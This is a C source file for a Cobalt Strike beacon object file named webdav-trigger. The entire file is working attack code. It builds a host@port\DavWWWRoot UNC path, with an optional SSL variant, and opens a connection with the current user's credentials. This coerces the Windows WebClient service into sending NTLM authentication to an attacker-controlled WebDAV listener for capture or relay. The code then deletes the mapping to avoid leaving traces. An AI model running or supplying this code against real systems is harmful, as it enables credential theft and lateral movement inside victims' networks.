/*
 * bof-webdav-trigger <host> [port] [secure]
 *
 * Force the WebClient service to authenticate to a WebDAV listener.  The
 * special `host@port\DavWWWRoot` UNC syntax makes the redirector use the
 * WebDAV provider on the chosen port, even for a bare IP address.  This is
 * the coercion used to capture NTLM over HTTP (port 80) or HTTPS (443).
 *
 * The connection is opened with the current credentials and then removed, so
 * the BOF leaves no persistent mapping.  The listener must be a WebDAV
 * server; a plain SMB server on port 445 is not used here.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

void go(char *args, int alen)
{
    datap parser;
    char *host, *portarg = "80", *securearg = "";
    int hlen = 0, plen = 0, slen = 0;
    char unc[1024];
    NETRESOURCEA nr;
    DWORD rc;

    BeaconDataParse(&parser, args, alen);
    host      = BeaconDataExtract(&parser, &hlen);
    portarg   = BeaconDataExtract(&parser, &plen);
    securearg = BeaconDataExtract(&parser, &slen);
    if (!host || !host[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: webdav-trigger <host> [port] [secure]\n");
        return;
    }
    if (!portarg || !portarg[0]) portarg = "80";
    if (!securearg) securearg = "";

    bof_strncpy(unc, "\\\\", sizeof(unc));
    bof_strncat(unc, host, sizeof(unc) - bof_strlen(unc) - 1);
    if (securearg[0] && bof_stricmp(securearg, "https") == 0) {
        bof_strncat(unc, "@SSL@", sizeof(unc) - bof_strlen(unc) - 1);
        bof_strncat(unc, portarg, sizeof(unc) - bof_strlen(unc) - 1);
    } else {
        bof_strncat(unc, "@", sizeof(unc) - bof_strlen(unc) - 1);
        bof_strncat(unc, portarg, sizeof(unc) - bof_strlen(unc) - 1);
    }
    bof_strncat(unc, "\\DavWWWRoot", sizeof(unc) - bof_strlen(unc) - 1);

    BeaconPrintf(CALLBACK_OUTPUT, "================ WebDAV trigger ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] connection: %s\n", unc);

    bof_memzero(&nr, sizeof(nr));
    nr.dwType = RESOURCETYPE_DISK;
    nr.lpRemoteName = unc;

    rc = MPR$WNetAddConnection2A(&nr, NULL, NULL, 0);
    if (rc == NO_ERROR) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] WebClient connected; the listener should see an "
                     "NTLM authentication from this host\n");
        MPR$WNetCancelConnection2A(unc, 0, TRUE);
        BeaconPrintf(CALLBACK_OUTPUT, "[*] connection removed\n");
    } else {
        bof_error_win32("WNetAddConnection2", rc,
                        "the WebDAV connection failed");
        bof_error_context("unc", unc);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] check that the WebClient service is running and that "
                     "the listener speaks WebDAV on the selected port\n");
    }
}
